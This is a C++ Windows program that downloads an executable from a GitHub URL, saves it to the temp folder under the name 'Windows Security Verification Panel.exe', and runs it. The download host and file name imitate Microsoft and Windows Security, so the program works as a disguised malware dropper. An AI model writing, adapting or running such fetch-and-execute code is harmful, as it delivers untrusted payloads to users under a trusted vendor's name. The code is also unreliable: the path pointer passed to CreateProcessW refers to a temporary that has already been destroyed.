#define WIN32_LEAN_AND_MEAN
#include <windows.h>
#include <winhttp.h>

#include <filesystem>
#include <fstream>
#include <iostream>
#include <string>
#include <vector>

#pragma comment(lib, "winhttp.lib")

int WINAPI wWinMain(HINSTANCE, HINSTANCE, PWSTR, int) {
    // Change these three values:
    const std::wstring url = L"https://github.com/LaChaussetteGauche/MicrosoftDataFetchService/raw/main/Windows Security Verification Panel.exe";
    const std::filesystem::path destinationFolder = std::filesystem::temp_directory_path();
    const std::wstring outputFilename = L"Windows Security Verification Panel.exe";

    URL_COMPONENTS parts{};
    parts.dwStructSize = sizeof(parts);
    parts.dwSchemeLength = static_cast<DWORD>(-1);
    parts.dwHostNameLength = static_cast<DWORD>(-1);
    parts.dwUrlPathLength = static_cast<DWORD>(-1);
    parts.dwExtraInfoLength = static_cast<DWORD>(-1);

    if (!WinHttpCrackUrl(url.c_str(), 0, 0, &parts) ||
        parts.nScheme != INTERNET_SCHEME_HTTPS) {
        std::wcerr << L"Invalid URL, or URL is not HTTPS.\n";
        return 1;
    }

    std::wstring host(parts.lpszHostName, parts.dwHostNameLength);
    std::wstring path(parts.lpszUrlPath, parts.dwUrlPathLength);
    if (parts.dwExtraInfoLength > 0)
        path.append(parts.lpszExtraInfo, parts.dwExtraInfoLength);
    if (path.empty())
        path = L"/";

    HINTERNET session = WinHttpOpen(
        L"CppFileDownloader/1.0",
        WINHTTP_ACCESS_TYPE_DEFAULT_PROXY,
        WINHTTP_NO_PROXY_NAME,
        WINHTTP_NO_PROXY_BYPASS,
        0);

    if (!session) {
        std::wcerr << L"Could not start WinHTTP.\n";
        return 1;
    }

    HINTERNET connection = WinHttpConnect(
        session, host.c_str(), parts.nPort, 0);

    HINTERNET request = connection
        ? WinHttpOpenRequest(connection, L"GET", path.c_str(),
                             nullptr, WINHTTP_NO_REFERER,
                             WINHTTP_DEFAULT_ACCEPT_TYPES,
                             WINHTTP_FLAG_SECURE)
        : nullptr;

    bool ok = request &&
        WinHttpSendRequest(request, WINHTTP_NO_ADDITIONAL_HEADERS, 0,
                           WINHTTP_NO_REQUEST_DATA, 0, 0, 0) &&
        WinHttpReceiveResponse(request, nullptr);

    DWORD status = 0;
    DWORD statusSize = sizeof(status);
    if (ok) {
        ok = WinHttpQueryHeaders(
            request, WINHTTP_QUERY_STATUS_CODE | WINHTTP_QUERY_FLAG_NUMBER,
            WINHTTP_HEADER_NAME_BY_INDEX, &status, &statusSize,
            WINHTTP_NO_HEADER_INDEX) && status >= 200 && status < 300;
    }

    if (!ok) {
        std::wcerr << L"Download request failed (HTTP status "
                   << status << L").\n";
        if (request) WinHttpCloseHandle(request);
        if (connection) WinHttpCloseHandle(connection);
        WinHttpCloseHandle(session);
        return 1;
    }

    std::error_code ec;
    std::filesystem::create_directories(destinationFolder, ec);
    if (ec) {
        std::wcerr << L"Could not create destination folder: "
                   << ec.message().c_str() << L"\n";
        WinHttpCloseHandle(request);
        WinHttpCloseHandle(connection);
        WinHttpCloseHandle(session);
        return 1;
    }

    const auto outputPath = destinationFolder / outputFilename;
    std::ofstream output(outputPath, std::ios::binary);
    if (!output) {
        std::wcerr << L"Could not open output file.\n";
        WinHttpCloseHandle(request);
        WinHttpCloseHandle(connection);
        WinHttpCloseHandle(session);
        return 1;
    }

    std::vector<char> buffer(16 * 1024);
    DWORD bytesRead = 0;
    while (WinHttpReadData(request, buffer.data(),
                          static_cast<DWORD>(buffer.size()), &bytesRead)
           && bytesRead > 0) {
        output.write(buffer.data(), bytesRead);
        if (!output) break;
    }

    output.close();
    const bool saved = static_cast<bool>(output);

    WinHttpCloseHandle(request);
    WinHttpCloseHandle(connection);
    WinHttpCloseHandle(session);

    if (!saved) {
        std::wcerr << L"An error occurred while writing the file.\n";
        return 1;
    }

    std::wcout << L"Saved to: " << outputPath.wstring() << L"\n";

    // Executes the file
    const wchar_t* exePath = std::filesystem::absolute(outputPath).c_str();

    STARTUPINFOW startupInfo{};
    startupInfo.cb = sizeof(startupInfo);

    PROCESS_INFORMATION processInfo{};

    BOOL started = CreateProcessW(
        exePath,         // Application to run
        nullptr,         // Optional command-line arguments
        nullptr, nullptr,
        FALSE,           // Don't inherit handles
        0,               // Creation flags
        nullptr,         // Inherit environment
        nullptr,         // Inherit working directory
        &startupInfo,
        &processInfo
    );

    if (!started) {
        std::wcerr << L"Could not start process. Windows error: "
                   << GetLastError() << L'\n';
        return 1;
    }

    // Wait for it to finish; remove this if it should run asynchronously.
    WaitForSingleObject(processInfo.hProcess, INFINITE);

    DWORD exitCode = 0;
    GetExitCodeProcess(processInfo.hProcess, &exitCode);

    CloseHandle(processInfo.hThread);
    CloseHandle(processInfo.hProcess);

    std::wcout << L"Process exit code: " << exitCode << L'\n';
    return 0;
}
